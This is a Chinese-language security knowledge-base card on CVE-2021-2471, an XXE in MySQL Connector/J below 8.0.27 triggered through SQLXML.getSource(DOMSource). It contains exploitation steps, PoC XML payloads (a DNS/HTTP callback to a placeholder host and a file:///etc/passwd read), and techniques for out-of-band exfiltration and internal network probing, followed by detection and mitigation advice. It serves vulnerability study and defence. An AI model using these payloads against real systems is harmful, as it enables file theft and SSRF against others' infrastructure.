---
id: web-java-component-mysql-connector-j-sqlxml-getsource-dom-xxe
title: MySQL Connector/J < 8.0.27 SQLXML.getSource(DOMSource) XXE：驱动内 DocumentBuilderFactory 未禁外部实体
type: scenario
domain: web
path: web/java/component
technique: mysql-connector-j-sqlxml-getsource-dom-xxe
tags:
- java
- mysql
- connector-j
- jdbc
- xxe
- sqlxml
- cve-2021-2471
- second-order
- ssrf
- file-read
cve:
- CVE-2021-2471
severity: high
confidence: medium
affected_versions: < MySQL JDBC 8.0.27
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V868
  verified_at: '2026-11-16T18:08:50+08:00'
  notes: 已对照原文与图01（8.0.26/8.0.27 MysqlSQLXML.java diff）核对：DOMSource 分支 8.0.26 仅 setNamespaceAware(true) 即 builder.parse，8.0.27 补 FEATURE_SECURE_PROCESSING/disallow-doctype-decl/external-entities 等 feature，SAXSource 分支同修；原文明确影响版本「< MySQL JDBC 8.0.27」，已按原文 set-versions；PoC 代码与原文一致。未验证点：原文未展示 DNS 回连/文件读取实际结果，PoC 未在本机复跑；frontmatter 无 sources/source_url（全库惯例）。
url: /docs/web/java/component/web-java-component-mysql-connector-j-sqlxml-getsource-dom-xxe/
draft: false
kb_aliases:
- CVE-2021-2471
- JDBC XXE
- MysqlSQLXML XXE
- SQLXML getSource XXE
- JDBC 驱动 XXE
- 二次 XXE
---

## 一句话结论

MySQL Connector/J 8.0.27 之前版本在 `MysqlSQLXML.getSource(DOMSource.class)` 分支里用 `DocumentBuilderFactory.newInstance()` 创建解析器，只设置了 `setNamespaceAware(true)`，没有关闭 DTD/外部实体；当应用把攻击者可影响的 XML（来自数据库列或 `SQLXML.setString`）交给 `getSource(DOMSource.class)` 解析时，`<!DOCTYPE ... <!ENTITY % remote SYSTEM "http://...">` 会被真实展开，形成二次 XXE：可发起 SSRF/DNS 外带，配合 `file://` 实体还能把本地文件内容读进 DOM 返回给应用。

## 原理

- **SQLXML 的 DOMSource 路径**：JDBC 4.0 的 `SQLXML` 允许应用把 XML 列取成对象，再用 `getSource(DOMSource.class)` 得到 DOM 树。Connector/J 8.0.26 的实现中，DOMSource 分支大致为：`DocumentBuilderFactory builderFactory = DocumentBuilderFactory.newInstance(); builderFactory.setNamespaceAware(true); DocumentBuilder builder = builderFactory.newDocumentBuilder(); ... builder.parse(inputSource)`，其中 `inputSource` 来自结果集字符流（`fromResultSet=true`）或 `SQLXML.setString` 保存的 `stringRep`。
- **默认不安全的 JAXP**：`DocumentBuilderFactory` 默认允许 DOCTYPE 与外部实体，只有调用了 `FEATURE_SECURE_PROCESSING`、`disallow-doctype-decl`、`external-general-entities=false`、`external-parameter-entities=false`、`load-external-dtd=false` 才会阻止 XXE。8.0.26 的 DOMSource 分支一个都没设置，因此解析器会加载外部 DTD、展开参数实体与一般实体；同一文件中 SAXSource 分支在 8.0.26 也未加固（8.0.27 的补丁对两个分支都加上了上述 feature）。
- **二次 XXE 的数据流**：恶意 XML 先被写入数据库字段（SQL 注入、XML 导入功能、用户可编辑的配置/资料字段等），应用之后通过 `ResultSet.getSQLXML(column)` 读出并调用 `getSource(DOMSource.class)`；解析发生在 JDBC 驱动内部，应用自身的 XML 解析加固代码不会覆盖这条路径。
- **可达危害**：参数实体 `%remote;` 会让 JVM 向攻击者地址发起 HTTP/DNS 请求（SSRF/DNS 外带，可用于确认漏洞或探测内网）；一般实体可引用 `file:///etc/passwd`、`file:///c:/windows/win.ini`，展开后的内容进入 DOM，若应用回显/保存/后续处理该 DOM，就能读到文件；也可指向内网 HTTP 服务做 SSRF。
- **为什么是驱动的问题**：应用只是调用标准 JDBC API，解析器的安全配置由驱动在内部决定；因此即使业务代码没有手写 XML 解析，也会继承驱动默认的不安全配置。补丁 8.0.27 在 `MysqlSQLXML` 中补上 OWASP XXE 防护 feature，正是修复这个 sink。

## 触发条件

- 使用 MySQL Connector/J（`mysql-connector-java`）版本低于 8.0.27（原文标注 `< MySQL JDBC 8.0.27`）。
- 应用代码对攻击者可影响的 XML 调用 `SQLXML.getSource(DOMSource.class)`（或同文件中未加固的 SAXSource 分支）。
- 攻击者能把恶意 XML 写入数据库字段（SQL 注入、导入/编辑功能、外部数据源同步等），或能控制 `SQLXML.setString` 的入参。
- JVM 允许出站访问攻击者地址（HTTP/DNS）或能读取目标本地文件；无出站时可用错误回显/时间侧信道尝试。

## 利用步骤

1. 确认驱动版本：查看应用依赖、报错 banner、`DatabaseMetaData.getDriverVersion()` 等，判断是否 < 8.0.27。
2. 审计/搜索代码中的 `getSQLXML` 与 `getSource(DOMSource.class)` 组合，定位 XML 来自哪个列、哪个功能可以写入该列。
3. 通过 SQL 注入、XML 导入、用户配置等入口把探测 XML 写入该字段：
   `<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://<dnslog>">%remote;]><root/>`
4. 触发应用调用 `getSource(DOMSource.class)`，观察 DNS/HTTP 回连；有回连即确认 XXE。
5. 文件读取：改用一般实体 `<!ENTITY xxe SYSTEM "file:///etc/passwd">` 并在 XML 中引用 `&xxe;`，让应用把 DOM 内容回显/保存/二次输出；无回显时用参数实体把文件内容拼进外带 URL（受 URL 长度与编码限制）。
6. 内网探测：把实体 URL 指向内网地址/端口，结合响应时间或错误差异判断可达性。

## PoC

```java
// 应用侧：从数据库读取 XML 列并交给驱动解析（漏洞触发点）
Statement statement = connection.createStatement();
statement.execute("select * from login_xml");
ResultSet resultSet = statement.getResultSet();
while (resultSet.next()) {
    SQLXML sqlxml = resultSet.getSQLXML("passwd");
    DOMSource domSource = sqlxml.getSource(DOMSource.class);   // 8.0.26 及以下触发 XXE
    Document document = (Document) domSource.getNode();
}
```

```xml
<!-- 先写入数据库字段的探测 XML（DNS/HTTP 外带） -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://<dnslog-domain>/">
%remote;]>
<root/>
```

```xml
<!-- 文件读取变体：内容进入 DOM，需应用回显/保存该 DOM -->
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

## 变体与关联

- **变体（分支）**：同一文件的 SAXSource 分支在 8.0.26 也未加固，补丁一并修复；若应用调用 `getSource(SAXSource.class)`，同样可触发。
- **变体（数据来源）**：`fromResultSet=true` 走结果集字符流；`SQLXML.setString(str)` 走 `stringRep`，两条都会进入 `builder.parse`。
- **变体（外带通道）**：HTTP/DNS 外带确认；文件内容可用参数实体拼进 URL，或利用应用回显/异常信息带出；无出站时可尝试内网 SSRF 与错误差异。
- **关联**：[[web-generic-xxe-java-parser-api-audit-seven-sinks]]（Java 七类 XML 解析器 sink 的审计与 setFeature 三件套）、[[web-generic-xxe-inband-file-read-default-insecure]]（JAXP 默认不安全导致有回显文件读取）、[[web-generic-xxe-java-netdoc-file-directory-listing]]（file/netdoc 读文件与列目录）、[[web-java-component-mysql-connector-j-cve-2024-37704-setblob-gbk-wide-byte-sqli]]（同驱动另一条 CVE 的组件卡）。

## 检测与防御

- **升级**：MySQL Connector/J 升级到 8.0.27 及以上（以官方公告为准），或确认所用分支已包含 `MysqlSQLXML` 的 setFeature 补丁。
- **JVM 全局加固**：设置 `javax.xml.accessExternalDTD=""`、`javax.xml.accessExternalSchema=""`（JDK 8+ 的 JAXP 属性），或在启动参数中启用 XML 安全处理；应用侧自定义 `DocumentBuilderFactory` 时统一套用 XXE 三件套。
- **数据侧**：对存入数据库再解析的 XML 做 schema 校验与 DTD 拒绝；不信任任何来自用户/外部数据源的 XML；对 SQLXML 使用点做代码审计。
- **检测**：JVM 进程出现异常出站 HTTP/DNS 请求（尤其带实体路径特征）；应用日志出现 `DocumentBuilder.parse` 相关的 `SAXParseException`、`IOException`（实体解析失败）；数据库 XML 字段中出现 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM` 等特征。
- **响应**：确认 XXE 后排查是否读取了本地文件/探测了内网，轮换同环境凭据并升级驱动。
